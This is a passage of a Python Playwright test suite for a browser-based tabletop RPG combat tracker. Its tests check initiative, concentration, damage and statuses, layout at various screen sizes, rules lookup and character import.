    a.click('[data-act="clear"]'); a.click('[data-act="clear"]'); a.click('[data-act="undo"]')
    eq(a.e("S.list.length"), 1, "undo clear all")
    a.select(m); a.status("Prone"); a.click('[data-act="undo"]')
    eq(a.c(m)["conds"], [], "undo statuses")
    a.pg.reload(); a.pg.wait_for_function("window.STARTED === true")
    eq(a.e("S.list.length"), 1, "state after undo was saved")


@test
def concentration_reminders(b):
    a = App(b)
    m, p = a.mon("mm-goblin-warrior")[0], a.pc("Caster", hp=30)
    a.e(f"findC({m}).hp=findC({m}).max=50;findC({m}).conds.push('Concentrating');findC({p}).conds.push('Concentrating')")
    a.select(m, p); a.pad("dmg", 26)
    t = a.pg.inner_text("#toast")
    check("DC 13" in t and "DC 10" not in t.split("Caster")[0], f"DC = half damage, min 10: {t}")
    a.select(p); a.pad("dmg", 40)
    check("Concentrating" not in a.c(p)["conds"] and "loses concentration" in a.pg.inner_text("#toast"), "0 HP ends concentration")


@test
def simpler_screens(b):
    a = App(b)
    a.click('[data-act="start"][data-s="party"]')
    check(a.pg.query_selector('[data-act="addparty"]'), "empty screen: Add your party opens the party tab")
    a.click('#drawer .dh .tab.on')
    m = a.mon("mm-goblin-warrior")[0]
    a.e(f"findC({m}).conds.push('Prone');renderBoard()")
    check("Prone." not in a.pg.inner_text("#tbl"), "rule text hidden on unselected rows")
    a.e(f"ui.more=false;ui.sel={{}};ui.sel[{m}]=true;renderBoard()")
    check("Prone." in a.pg.inner_text("#tbl"), "rule text shown on selected rows")
    check(not a.pg.query_selector('[data-k="maxreset"]'), "rare pad buttons hidden")
    a.click('[data-act="padmore"]')
    check(a.pg.query_selector('[data-k="maxreset"]'), "More shows them")


@test
def off_turn_info_and_dc(b):
    a = App(b)
    m = a.mon("mm-goblin-warrior")[0]
    p = a.pc("Bard", abil={"str": 8, "dex": 14, "con": 12, "int": 10, "wis": 12, "cha": 17}, pp=13,
             parsed=[{"class": "bard", "subclass": "", "level": 5}, {"class": "rogue", "subclass": "arcane trickster", "level": 3}],
             saves={"str": -1, "dex": 5, "con": 1, "int": 0, "wis": 1, "cha": 6}, saveProf=["dex", "cha"])
    a.e(f"findC({m}).init=20;findC({p}).init=5;findC({m}).conds.push('3/4 cover');renderBoard()")
    check("20" in a.pg.inner_text(f'tr[data-id="{m}"] .acb'), "row shows current AC, not base")
    check("\U0001F441 9" in a.pg.inner_text(f'tr[data-id="{m}"]'), "monster passive Perception on row")
    a.click(f'tr[data-id="{m}"] [data-act="rx"]')
    eq(a.c(m).get("rx"), True, "reaction marked used")
    a.click('[data-act="next"]')
    eq(a.c(m).get("rx"), False, "reaction resets on own turn")
    a.e(f"findC({m}).conds.push('Stunned');renderBoard()")
    check("No reactions" in a.pg.inner_text(f'tr[data-id="{m}"]'), "stunned: no reactions")
    a.click('[data-act="next"]')
    t = a.pg.inner_text("#turn")
    check("DC 14" in t and "+6 to hit" in t and "DC 11" in t, "multiclass DCs: bard 8+3+3, arcane trickster 8+3+0")
    check("Saves" not in t and "Proficiency +" in t and "STR " in t, "player card: proficiency and ability modifiers, no saves")
    a.click('#turn [data-act="tcol"]')
    check("+6 to hit" not in a.pg.inner_text("#turn"), "Hide details hides the player card body")
    a.click('#turn [data-act="tcol"]')
    check("+6 to hit" in a.pg.inner_text("#turn"), "Show details brings it back")
    a.e("ui.drawer=false;S.edit=null;renderAll()"); a.click(f'tr[data-id="{m}"] .acb')
    check(a.e("!ui.drawer||S.tab!=='edit'"), "tapping AC no longer opens Edit"); check(a.e(f"!!ui.sel[{m}]"), "tapping AC selects the row")
    a.click(f'tr[data-id="{m}"] [data-act="edit"]')
    eq((a.e("S.tab"), a.e("S.edit")), ("edit", m), "the pencil opens Edit")
    eq(a.errors, [], "errors:")


@test
@test_book
def legendary_and_auto_expiry(b):
    a = App(b)
    d = a.e("MON.find(function(m){return /in Lair/.test(((m.leg||[])[0]||['',''])[1])}).id")
    m = a.mon(d)[0]; p = a.pc("Hero"); q = a.pc("Mage")
    a.e(f"findC({m}).init=20;findC({p}).init=15;findC({q}).init=10;renderBoard()")
    a.click('[data-act="next"]')
    check(not a.pg.query_selector('#turn [data-act="laspend"], #turn [data-act="lact"]'), "no legendary prompt on its own turn")
    n = a.e(f"legOf(findC({m})).la")
    a.click('[data-act="lair"]')
    eq(a.e(f"legOf(findC({m})).la"), n + 1, "In lair adds a use")
    a.click('[data-act="next"]')
    check(not a.pg.query_selector('#turn [data-act="laspend"], #turn [data-act="lact"]'), "no prompt right after its own turn")
    a.select(m); a.status("Shield", search=True)
    a.select(m); a.status("Guiding Bolt", search=True)
    a.click('[data-act="next"]')
    a.click('#turn [data-act="lact"]:not([disabled])')
    if a.pg.is_visible('#pad'):
        if a.pg.query_selector('#pad [data-act=amiss]'): a.click('#pad [data-act=amiss]')
        else: a.click('#pad [data-act=tchip]'); a.click('#pad [data-act=papply]')
    check(a.c(m)["la"] >= 1, "a legendary action button spends its cost")
    a.e(f"findC({m}).la=1;save();renderBoard()")
    a.click(f'tr[data-id="{m}"] .pip[data-k="lr"].on')
    eq(a.c(m)["lr"], 1, "pip spends Legendary Resistance")
    a.click('[data-act="next"]')
    eq((a.c(m)["conds"], a.c(m)["la"], a.c(m)["lr"]), (["Guiding Bolt"], 0, 1), "Shield ends and actions refill on its turn; LR does not")
    a.click('[data-act="next"]'); a.click('[data-act="next"]')
    eq(a.c(m)["conds"], [], "Guiding Bolt ends at the end of the caster's next turn")
    a.click('[data-act="undo"]')
    eq(a.c(m)["conds"], ["Guiding Bolt"], "undo brings it back")
    eq(a.errors, [], "errors:")


@test
def concentration_links(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior", 2); p = a.pc("Cleric"); q = a.pc("Wizard")
    a.e(f"findC({p}).init=20;findC({q}).init=15;findC({g[0]}).init=10;findC({g[1]}).init=5;renderBoard()")
    a.click('[data-act="next"]')  # Cleric casts Bless on both players
    a.select(p, q); a.status("Blessed", search=True)
    check("Concentrating" in a.c(p)["conds"], "caster gets Concentrating")
    check("(Cleric)" in a.pg.inner_text(f'tr[data-id="{q}"]'), "chip names the caster")
    a.click('[data-act="next"]')  # Wizard hastes himself, then is knocked out later
    a.select(q); a.status("Hasted", search=True)
    a.select(g[0], g[1]); a.status("Slowed", search=True)  # second concentration spell replaces Haste
    eq(("Hasted" in a.c(q)["conds"], "Lethargic" in a.c(q)["conds"]), (False, True), "new concentration ends Haste, Lethargic follows")
    a.click(f'tr[data-id="{p}"] [data-act="cond"][data-c="Concentrating"]')
    eq(["Blessed" in a.c(x)["conds"] for x in (p, q)], [False, False], "dropping concentration removes Bless")
    a.e(f"findC({q}).hp=0;renderBoard()")
    eq(["Slowed" in a.c(x)["conds"] for x in g], [False, False], "caster at 0 HP drops Slow")
    eq(a.errors, [], "errors:")


@test
def lair_saved_with_encounter(b):
    a = App(b)
    a.e("addMon(MON.find(function(m){return (m.leg||[]).length}).id,1);S.lair=true;ui.encName='Lair fight';ui.encNote='';encSave();S.list=[];S.lair=false;encLoad(S.enc[0],false)")
    eq(a.e("S.lair"), True, "loading restores In lair")
    eq(a.errors, [], "errors:")


def layout_case(b, w, h):
    a = App(b, w, h)
    a.mon("mm-skeleton", 3); a.pc("Hero")
    eq(a.pg.evaluate("document.documentElement.scrollWidth<=innerWidth+1"), True, f"{w}px: no sideways scroll")
    a.select(*a.j("S.list.map(function(c){return c.id})"))
    a.e("S.stat='mm-skeleton';S.statC=S.list[0].id;S.tab='stat';ui.drawer=true;ui.menu=true;renderDrawer();renderBoard()")
    vis = a.pg.evaluate("""()=>{const b=document.querySelector('[data-act=mapply]').getBoundingClientRect();
        const t=document.elementFromPoint(b.left+b.width/2,b.top+b.height/2);return !!(t&&t.closest('[data-act=mapply]'))}""")
    eq(vis, True, f"{w}x{h}: status Apply reachable with stat block open")
    a.e("ui.menu=false;" + ("ui.drawer=false;renderDrawer();" if w < 600 else "") + "renderPad()")
    vis = a.pg.evaluate("""()=>{const b=document.querySelector('[data-act=papply]').getBoundingClientRect();
        const t=document.elementFromPoint(b.left+b.width/2,b.top+b.height/2);return !!(t&&t.closest('[data-act=papply]'))}""")
    eq(vis, True, f"{w}x{h}: Damage button reachable")
    eq(a.errors, [], "errors:")


for _w, _h in [(390, 844), (820, 1180), (1024, 768), (1180, 820), (1366, 768), (1920, 1080)]:
    TESTS.append(functools.update_wrapper(lambda b, w=_w, h=_h: layout_case(b, w, h), layout_case))
    TESTS[-1].__name__ = f"layout_{_w}x{_h}"


@test
def xp_calculator_and_end_combat(b):
    a = App(b)
    a.e("S.lib=[{id:'l1',name:'A',ac:12,hp:20,ib:0,lvl:3},{id:'l2',name:'B',ac:12,hp:20,ib:0,parsed:[{class:'bard',level:2},{class:'wizard',level:1}]}];"
        "addPc(S.lib[0]);addPc(S.lib[1]);var m=MON.find(function(x){return x.cr==='1';});addMon(m.id,2);renderBoard()")
    t = a.pg.inner_text("#xpb")
    check("400" in t and "Moderate" in t, "2 x CR 1 = 400 XP vs two level-3 budgets (300/450/800): " + t)
    a.e("S.list.forEach(function(c){if(c.init==null)c.init=10;});renderBoard()")
    a.click('[data-act="next"]')
    check(a.pg.is_hidden("#xpb"), "XP bar hidden while combat runs")
    a.e("S.list[2].hp=3;S.list[2].conds.push('Prone');renderBoard()")
    a.click('[data-act="endc"]')
    check(a.e("S.turnId") is None and a.e("S.round") == 1, "combat ended")
    check(a.e("S.list[2].hp") == 3 and "Prone" in a.j("S.list[2].conds"), "HP and statuses kept")
    check(not a.pg.is_hidden("#xpb"), "XP bar back after combat")
    a.click('[data-act="undo"]')
    check(a.e("S.turnId") is not None, "undo restores combat")
    check(not a.errors, a.errors)


@test
def rules_reference(b):
    a = App(b)
    a.e("ui.drawer=true;S.tab='ref';renderDrawer()")
    a.pg.wait_for_selector('#refl button')
    a.pg.fill('#refq', 'fireb')
    a.pg.wait_for_timeout(60)
    check("Fireball" in a.pg.inner_text('#refl'), "search finds Fireball")
    a.click('#refl [data-n="Fireball"]')
    t = a.pg.inner_text('#drawer')
    check("8d6" in t and "Dexterity" in t, "spell card shows damage and save")
    a.click('[data-act="refback"]')
    a.pg.fill('#refq', 'prone')
    a.click('#refl [data-n="Prone"]')
    check("Prone" in a.pg.inner_text('#drawer'), "condition text shown")
    a.click('[data-act="refback"]')
    a.pg.fill('#refq', '')
    a.pg.select_option('#rc', 'warlock')
    a.pg.select_option('#rl', '0')
    names = a.pg.inner_text('#refl')
    check("Eldritch Blast" in names and "Fireball" not in names, "class + level filter")
    check(a.e("REF.spells.length") > 300, "SRD 5.2 spells loaded")
    check(not a.errors, a.errors)


@test
def effect_damage_and_status(b):
    a = App(b)
    a.e("S.lib=[{id:'l1',name:'A',ac:12,hp:20,ib:0,lvl:3}];addPc(S.lib[0]);S.list[0].init=5;"
        "var m=MON.find(function(x){return x.cr==='1';});addMon(m.id,2);S.list[1].init=4;S.list[2].init=3;renderAll()")
    a.e("ui.drawer=true;S.tab='add';S.sub='effects';renderDrawer()")
    a.pg.fill('#fxname', 'Rockfall'); a.pg.fill('#fxinit', '20'); a.pg.fill('#fxdd', '2d6')
    a.pg.select_option('#fxdt', 'bludgeoning'); a.pg.select_option('#fxsv', '1'); a.pg.fill('#fxdc', '13')
    a.pg.select_option('#fxst', 'Prone'); a.pg.select_option('#fxdur', 'fx')
    a.click('[data-act="addfx"]')
    fx = a.j("S.list.find(function(c){return c.kind==='fx';})")
    check(fx["dd"] == "2d6" and fx["st"] == "Prone" and fx["dc"] == 13, fx)
    a.click('[data-act="next"]')
    check("DEX save DC 13" in a.pg.inner_text('#turn'), "turn card shows payload")
    a.click('[data-act="fxgo"]')
    check(a.e("ui.dsv") == 1, "Defences drawer set to DEX")
    a.select(2, 3)
    a.pad("dmg", 7)
    check(a.e("S.list[1].hp") == a.e("S.list[1].max") - 7, "damage applied")
    check("Prone" in a.j("S.list[1].conds") and "Prone" in a.j("S.list[2].conds"), "status on failed save")
    a.select(1)
    a.pad("half", 7)
    check("Prone" not in a.j("S.list[0].conds"), "no status on half")
    for _ in range(4):
        a.click('[data-act="next"]')
    check(a.e("S.turnId") == fx["id"] and "Prone" not in a.j("S.list[1].conds"), "Prone ended when the effect acts again")
    check(not a.errors, a.errors)


@test
def party_list_tools(b):
    a = App(b, 390, 844)
    a.e("S.lib=[];for(var i=0;i<20;i++)S.lib.push({id:'l'+i,name:'Char '+String.fromCharCode(65+i),ac:12,hp:20,ib:0});ui.drawer=true;S.tab='add';S.sub='party';renderDrawer()")
    a.pg.check('[data-act="at"][data-l="l15"]')
    check("Char P" in a.pg.inner_text('.dfoot'), "footer names the ticked character")
    box = a.pg.query_selector('.dfoot').bounding_box()
    check(box["y"] + box["height"] <= 845, "add button visible without scrolling")
    a.pg.fill('#pq', 'char t')
    check(a.pg.query_selector_all('#plist .lib').__len__() == 1, "search filters")
    a.pg.fill('#pq', '')
    a.e("renderDrawer()")
    check("Char P" in a.pg.inner_text('#plist .lib'), "ticked character pinned first")
    a.click('[data-act="addparty"]')
    a.e("addMon(MON.find(function(x){return x.cr==='1';}).id,2);renderDrawer()")
    check("×2" in a.pg.inner_text('.esum'), "encounter summary shows monsters")
    a.click('[data-act="sumrm"]')
    eq(a.e("S.list.filter(function(c){return c.kind==='mon'}).length"), 1, "minus removes one")
    a.click('[data-act="libclear"]')
    a.click('[data-act="libclear"]')
    eq(a.j("S.lib.map(function(l){return l.name})"), ["Char P"], "delete all keeps characters in the encounter")
    w = a.pg.evaluate("document.querySelector('#tbl').getBoundingClientRect().right")
    check(w <= 390, "phone table fits the screen")
    check(not a.errors, a.errors)


@test
def stat_block_dice_and_spell_links(b):
    a = App(b)
    a.pg.wait_for_function("window.__e('REF&&REF.spells.length>0')")
    h = a.e("rich('Melee Attack Roll: +4, reach 5 ft. Hit: 6 (1d8 + 2) Slashing damage. DC 13')")
    check('<span class="dice">6 (1d8 + 2)</span>' in h and '<span class="hit">+4</span>' in h and 'dcx' in h, h)
    check('spl' not in a.e("rich('A shield bash: 4 (1d4) damage.')"), "lowercase words are not linked")
    h2 = a.e("rich('Bright Light. Fly Speed 20 ft. Fear Ray. Shield Bash. Under a Bless spell it has the Paralyzed condition.')")
    check(h2.count('class="spl"') == 1 and 'data-n="Bless"' in h2, "spells link outside casting text, ability names don't: " + h2)
    check('class="spl cnd" data-act="spl" data-n="Paralyzed"' in h2, "conditions are linked")
    h3 = a.e("rich('Hit: 7 (2d6) Cold damage. Bludgeoning, Piercing, and Slashing damage. Fire Aura.')")
    check(h3.count('class="dt ') == 4 and 'dt-cold' in h3 and 'Fire Aura' in h3, "damage types marked only before 'damage': " + h3)
    m = a.e("MON.find(function(x){return (x.actions||[]).concat(x.traits||[]).some(function(t){return /casts/.test(t[1])&&/Mage Hand/.test(t[1]);})&&/ condition/.test(JSON.stringify(x));}).id")
    a.e(f"ui.drawer=true;S.tab='stat';S.stat='{m}';S.statC=null;renderDrawer()")
    a.click('#drawer a.spl[data-n="Mage Hand"]')
    check(a.e("S.tab") == "ref" and "Mage Hand" in a.pg.inner_text('#drawer'), "spell link opens the rule")
    a.click('[data-act="refback"]')
    check(a.e("S.tab") == "stat", "back returns to the stat block")
    a.click('#drawer a.cnd')
    check(a.e("S.tab") == "ref" and a.e("REF.conditions[ui.ref]") is not None, "condition link opens the condition text")
    check(not a.errors, a.errors)


@test
@test_book
def roll_tables_laid_out(b):
    a = App(b)
    n = a.e("MON.filter(function(m){return ['traits','actions','bonus','react','leg'].some(function(k){return (m[k]||[]).some(function(t){return blk(rich(t[1])).indexOf('class=\"ro\"')>=0;});});}).map(function(m){return m.name;}).sort().join(',')")
    for x in ["Gloom Watcher", "Daze Crawler", "Gibbering Mouther"]:
        check(x in n.split(","), x + " roll table laid out: " + n)
    a.e("ui.drawer=true;S.tab='stat';S.stat='tb-gloom-watcher';S.statC=null;renderDrawer()")
    eq(a.e("document.querySelectorAll('#drawer .ro>div').length"), 10, "ten rays")
    check("Befriending Ray" in a.e("document.querySelector('#drawer .ro .rh').textContent"), "ray names are headers")
    check(a.e("document.querySelectorAll('#drawer .ro .oc').length") >= 12, "failure/success on their own lines")
    check("<div" not in a.e("blk(rich('Melee Attack Roll: +4, reach 5 ft. Hit: 6 (1d8 + 2) Slashing damage.'))"), "short actions unchanged")
    check('class="oc"' in a.e("blk(rich('Dexterity Saving Throw: DC 12. Failure: 7 (2d6) Fire damage. Success: Half damage.'))"), "short saves get outcome lines too")
    check(not a.errors, a.errors)


@test
def phone_toolbar_one_line(b):
    a = App(b)
    J = "(function(){var k=[].slice.call(document.querySelectorAll('#bar>button')).filter(function(x){return x.offsetParent});var t=k.map(function(x){return Math.round(x.getBoundingClientRect().top)});return Math.max.apply(0,t)-Math.min.apply(0,t)+document.documentElement.scrollWidth-innerWidth})()"
    for w in (320, 360, 412):
        a.pg.set_viewport_size({"width": w, "height": 800})
        for started, armed in (("null", "false"), ("null", "true"), ("'z'", "false")):  # Clear is hidden on phones in combat
            if True:
                a.e(f"S.turnId={started};ui.undo={{label:'x'}};ui.confirmClear={armed};renderBar()")
                eq(a.e(J), 0, f"toolbar on one line, no side scroll at {w}px (combat={started}, armed={armed})")
    check(not a.errors, a.errors)


@test
def tablet_toolbar_one_line(b):
    a = App(b)
    J = "(function(){var k=[].slice.call(document.querySelectorAll('#bar>button')).filter(function(x){return x.offsetParent});var t=k.map(function(x){return Math.round(x.getBoundingClientRect().top)});return Math.max.apply(0,t)-Math.min.apply(0,t)+document.documentElement.scrollWidth-innerWidth})()"
    for w, h in ((744, 1133), (768, 1024), (820, 1180), (834, 1194), (1024, 768), (1180, 820), (1366, 768), (1920, 1080)):
        a.pg.set_viewport_size({"width": w, "height": h})
        for started in ("null", "'z'"):
            for armed in ("false", "true"):
                a.e(f"S.turnId={started};ui.undo={{label:'x'}};ui.confirmClear={armed};ui.present=false;renderBar()")
                eq(a.e(J), 0, f"toolbar on one line at {w}x{h} (combat={started}, armed={armed})")
                eq(a.e("[].slice.call(document.querySelectorAll('#bar [data-act=endc] .tx,#bar [data-act=undo] .tx')).filter(function(x){return x.offsetParent}).length"), 0, f"End combat/Undo icon-only at {w}px")
    check(not a.errors, a.errors)


@test
def stat_tab_follows_selection(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]
    d = a.mon("mm-green-dragon-wyrmling")[0]
    p = a.pc("Aer")
    tap = lambda i: a.e(f"document.querySelector('tr.r[data-id=\"{i}\"] td:nth-child(2)').click()")
    tab = lambda: a.e("ui.drawer=true;renderDrawer();document.querySelector('#drawer [data-act=tab][data-t=stat]').click()")
    a.e(f"S.stat='mm-goblin-warrior';S.statC={g};save()")
    tap(d); tab()
    eq(a.e("S.statC"), d, "selected monster shown"); eq(a.e("S.stat"), "mm-green-dragon-wyrmling", "its stat block")
    tap(p); tab()
    eq(a.e("S.statC"), p, "latest tapped of several selected wins"); eq(a.e("S.stat"), "pc", "player sheet")
    a.e("finishPad();renderBoard()"); a.e(f"S.stat='mm-goblin-warrior';S.statC={g}"); tab()
    eq(a.e("S.statC"), p, "nothing selected: last selected creature")
    tap(d)
    eq(a.e("S.statC"), d, "open Stat block tab follows taps live")
    check("Wyrmling" in a.e("document.querySelector('#drawer').textContent"), "drawer redrawn")
    check(not a.errors, a.errors)


@test
def general_statuses_and_mage_armor(b):
    a = App(b)
    p = a.pc("Aer", ac=13, abil={"dex": 16})
    m = a.mon("mm-archmage")[0]
    a.select(p, m); a.e("ui.menu=true;renderPad()")
    sec = a.e("[].map.call(document.querySelectorAll('.menu .ms'),function(x){return x.firstChild.textContent.trim()})")
    eq(sec[:3], ["Conditions", "General", "Spells and effects"], "General section sits above spells")
    gen = a.e("[].map.call(document.querySelectorAll('.menu .mg')[1].querySelectorAll('.mi'),function(x){return x.dataset.c})")
    check("Half cover" in gen and "Dodging" in gen and "Total cover" in gen, gen)
    check("Bless" in a.e("document.querySelector('#mres').textContent"), "spell names shown (Bless, not Blessed)")
    a.e(f"findC({p}).conds.push('Mage Armor');findC({m}).conds.push('Mage Armor')")
    eq(a.e(f"effAC(findC({p}))"), 16, "Mage Armor: 13 + Dex 3")
    eq(a.e(f"effAC(findC({m}))"), 17, "higher natural AC kept")
    a.e(f"findC({p}).conds.push('Shield')"); eq(a.e(f"effAC(findC({p}))"), 21, "Shield stacks on Mage Armor")
    check(not a.errors, a.errors)


@test
def dndbeyond_import_and_merge(b):
    a = App(b)
    a.pc("Aer Prismray", ac=13, hp=14, saves={"str": -1, "dex": 3, "con": 0, "int": 5, "wis": 4, "cha": 0}, adv=["cha", "int", "wis"], res=[], cls="Illusion Wizard - 3")
    P = [dict(id=172192516, name="Aer Prismray", classes="School of Illusion Wizard 3", level=3, race="Gnome", abilities=dict(str=8, dex=16, con=10, int=16, wis=14, cha=10),
              initMod=3, passivePerception=14, ac=13, hp=14, acNote="", saves=dict(str=-1, dex=3, con=0, int=5, wis=4, cha=0), saveProf=["int", "wis"], advSaves=["cha", "int", "wis"],
              advNote="Against Magic", resist=[], immune=[], vulnerable=[], condImmune=[], speed="25 ft.", senses="Darkvision 60 ft.", spells=["Mage Armor", "Shield", "Color Spray"], url="u"),
         dict(id=5, name="Newbie", classes="Fighter 1", level=1, race="Human", abilities=dict(str=16, dex=12, con=14, int=8, wis=10, cha=10), initMod=1, passivePerception=10,
              ac=16, hp=12, saves={}, saveProf=["str", "con"], advSaves=[], resist=[], immune=[], vulnerable=[], condImmune=[], spells=[], url="v")]
    msg = a.e(f"ddbUpdate({json.dumps(P)})")
    check("1 new, 1 updated" in msg, msg)
    ks = a.e("ui.merge.map(function(m){return m.k})")
    eq(sorted(ks), ["adv", "cls", "ib"], "only real differences are asked (advantage note, class wording, init +2 vs +3)")
    eq(a.e("S.lib.find(function(l){return l.name==='Newbie'}).ac"), 16, "new D&D Beyond character added")
    a.e("ui.drawer=true;S.tab='add';S.sub='party';renderDrawer()")
    check(a.e("document.querySelectorAll('#drawer [data-act=muse]').length") == 3, "a Use button per difference")
    a.e("document.querySelector('#drawer [data-act=mkeep]').click()")
    a.e("document.querySelector('#drawer [data-act=muse]').click()")
    a.e("document.querySelector('#drawer [data-act=mall][data-v=\"1\"]').click()")
    eq(a.e("ui.merge.length"), 0, "all answered")
    eq(a.e("S.lib.find(function(l){return l.name==='Aer Prismray'}).ib"), 2, "kept value stays (first row: init)")
    eq(a.e("S.lib.find(function(l){return l.name==='Aer Prismray'}).advNote"), "Against Magic", "used value applied")
    a.e(f"ddbUpdate({json.dumps(P)})")
    eq(a.e("ui.merge.length"), 0, "kept and used answers are not asked again")
    eq(a.e("S.lib.find(function(l){return l.name==='Aer Prismray'}).speed"), "25 ft.", "speed filled in")
    # spells of creatures present float to the top of the status list
    a.e("addPc(S.lib.find(function(l){return l.name==='Aer Prismray'}));renderBoard()")
    pr = a.e("present()")
    check("Mage Armor" in pr and "Shield" in pr, pr)
    a.mon("mm-archmage")
    check("Fly" in a.e("present()") or "Mind Spike" in a.e("present()") or len(a.e("present()")) > len(pr), "monster spellcasting adds its spells")
    check(not a.errors, a.errors)


@test
def one_apply_damage_and_status(b):
    a = App(b)
    g = a.mon("mm-goblin-warrior")[0]
    a.e(f"findC({g}).hp=findC({g}).max=20")
    a.e("refLoad()"); a.pg.wait_for_function("window.__e(\"REF && REF.spells && REF.spells.length\") > 0")
    a.select(g); a.e("ui.amt=7;renderPad()")
    a.click('[data-act="padstatus"]'); a.pg.fill("#msearch", "shocking"); a.pg.wait_for_timeout(150)
    a.click('[data-act="mi"][data-c="Shocked"]')
    eq(a.e("ui.dtype"), "lightning", "picking Shocking Grasp sets lightning")
    a.click('[data-act="mapply"]')
    check("7 lightning damage" in a.pg.inner_text('[data-act="papply"]') and "Shocking Grasp" in a.pg.inner_text('[data-act="papply"]'), "Apply button sums it up")
    a.click('[data-act="papply"]')
    eq(a.c(g)["hp"], 13, "damage applied"); check("Shocked" in a.c(g)["conds"], "status applied in the same tap")
    # half + max HP down, then heal mode
    a.select(g); a.e("ui.amt=6;renderPad()"); a.click('[data-act="ptog"][data-k="half"]'); a.click('[data-act="ptog"][data-k="maxdn"]'); a.click('[data-act="papply"]')
    eq((a.c(g)["hp"], a.c(g)["max"]), (10, 17), "half damage also lowers max HP")
    a.select(g); a.e("ui.amt=5;ui.dtype='heal';renderPad()")
    check(a.e("document.querySelector('[data-act=ptog][data-k=half]').disabled"), "half only for damage")
    a.click('[data-act="papply"]'); eq(a.c(g)["hp"], 15, "heal mode")
    a.click('[data-act="undo"]'); eq(a.c(g)["hp"], 10, "one undo step")
    # extra damage: own type, own resistances (skeleton: vulnerable to bludgeoning, immune to poison)
    k = a.mon("mm-skeleton")[0]; a.e(f"findC({k}).hp=findC({k}).max=30")
    a.select(k); a.e("ui.amt=4;ui.dtype='bludgeoning';renderPad()")
    a.click('[data-act="ptog"][data-k="extra"]'); a.e("ui.amt=5;ui.dtype='poison';renderPad()")
    check("4 bludgeoning + 5 poison damage" in a.pg.inner_text('[data-act="papply"]'), a.pg.inner_text('[data-act="papply"]'))
    a.click('[data-act="papply"]'); eq(a.c(k)["hp"], 22, "8 bludgeoning (vulnerable) + 0 poison (immune)")
    # damage type wheel: spinning picks the type, the middle item opens the full list
    a.select(k); a.e("ui.amt=3;renderPad()"); a.pg.wait_for_timeout(300)
    a.e("var t=document.getElementById('twheel');t.scrollTop=(TORD.length+TORD.indexOf('fire'))*IH;t.dispatchEvent(new Event('scroll'))")
    eq(a.e("ui.dtype"), "fire", "type wheel sets the damage type")
    check("3 fire damage" in a.pg.inner_text('[data-act="papply"]'), "Apply label follows the wheel")
    a.e("var t=document.getElementById('twheel');t.scrollTop=(TORD.length-1)*IH;t.dispatchEvent(new Event('scroll'))")
    eq(a.e("ui.dtype"), "heal", "wheel loops: Heal sits just above Untyped")
    a.pg.wait_for_timeout(400)
    check(a.e("var t=document.getElementById('twheel');Math.round(t.scrollTop/IH)>=TORD.length&&Math.round(t.scrollTop/IH)<2*TORD.length"), "loop recentres after settling")
    eq(a.e("ui.dtype"), "heal", "still Heal after recentring")
    eq(a.e("TORD[1]"), "bludgeoning", "physical damage just below Untyped")
    a.e("renderPad()"); a.pg.wait_for_timeout(100)
    a.e("var k=TORD.length+TORD.indexOf(ui.dtype);document.querySelector('#twheel .wi[data-i=\"'+k+'\"]').click()")
    check(a.pg.is_visible('.tpick'), "tapping the middle type opens the list")
    a.click('.tpick [data-t="cold"]'); eq(a.e("ui.dtype"), "cold", "picked from the list")
    # middle of the wheel lines up with the band
    off = a.e("(function(){var w=document.getElementById('twheel'),b=w.parentNode.querySelector('.wband').getBoundingClientRect(),k=Math.round(w.scrollTop/IH),i=w.querySelector('.wi[data-i=\"'+k+'\"]').getBoundingClientRect();return Math.abs((i.top+i.bottom)/2-(b.top+b.bottom)/2)})()")
    check(off < 2, f"selected type centred in the band (off by {off}px)")
    check("Spin" not in a.pg.inner_text('#pad'), "no spin hint")
    a.e("finishPad();renderBoard()")
    # max HP only (Demilich Energy Drain, Otyugh bite): extra slot without damage
    a.select(g); a.click('[data-act="ptog"][data-k="extra"]'); a.e("ui.amt=4;ui.dtype='maxhp';renderPad()")
    a.click('[data-act="papply"]'); eq((a.c(g)["hp"], a.c(g)["max"]), (10, 13), "max HP lowered without damage")
    check(not a.errors, a.errors)


@test
def single_condition_spells_linked(b):
    a = App(b)
    k = a.pc("Caster"); g = a.mon("mm-goblin-warrior")[0]
    a.e(f"S.turnId={k};renderBoard()")
    a.select(g); a.status("Hold Person", search=True)
    cs = a.c(g)["conds"]
    check("Hold Person" in cs and "Paralyzed" in cs and "Incapacitated" in cs, cs)
    check("Concentrating" in a.c(k)["conds"], "caster concentrates")
    a.e(f"var c=findC({k});c.conds.splice(c.conds.indexOf('Concentrating'),1);save();renderBoard()")
    eq(a.c(g)["conds"], [], "concentration ends: spell, Paralyzed and Incapacitated all go")
    # a condition already there before the spell stays when the spell ends
    a.e(f"findC({g}).conds.push('Charmed');renderBoard()")
    a.select(g); a.status("Charm Person", search=True)
    a.e(f"var c=findC({g});c.conds.splice(c.conds.indexOf('Charm Person'),1);save();renderBoard()")
    eq(a.c(g)["conds"], ["Charmed"], "earlier Charmed is kept")
    # last held creature saves: offer to end concentration
    g2 = a.mon("mm-goblin-warrior")[0]
    a.e(f"S.turnId={k};renderBoard()"); a.select(g, g2); a.status("Hold Person", search=True)
    a.e(f"var c=findC({g});c.conds.splice(c.conds.indexOf('Hold Person'),1);save();renderBoard()")
    check(not a.pg.is_visible('#ccask'), "one target still held: no prompt")
    a.e(f"var c=findC({g2});c.conds.splice(c.conds.indexOf('Hold Person'),1);save();renderBoard()")
    check(a.pg.is_visible('#ccask') and "Hold Person" in a.pg.inner_text('#ccask'), "prompt when nobody is held")
    a.click('#ccask [data-v="end"]')
    check("Concentrating" not in a.c(k)["conds"], "End removes concentration")
    # area spells (Web) never ask
    a.e(f"S.turnId={k};renderBoard()"); a.select(g); a.status("Web", search=True)
    a.e(f"var c=findC({g});c.conds.splice(c.conds.indexOf('Web'),1);save();renderBoard()")
    check(not a.pg.is_visible('#ccask'), "Web keeps concentration silently")
    check("Concentrating" in a.c(k)["conds"], "still concentrating on Web")
    check(not a.errors, a.errors)


@test
@test_book
def action_parser_and_cards(b):
    a = App(b)
    P = lambda mid, n: a.j(f"actsOf(MON.find(function(m){{return m.id==='{mid}'}})).find(function(x){{return x.n==='{n}'}})")
    r = P("mm-green-dragon-wyrmling", "Rend")
    eq((r["kind"], r["atk"]["bonus"], r["atk"]["reach"]), ("atk", 4, 5), "attack roll read")
    eq([(d["dice"], d["type"]) for d in r["dmg"]], [("1d10+2", "slashing"), ("1d6", "poison")], "two damage parts with types")
    br = P("mm-green-dragon-wyrmling", "Poison Breath")
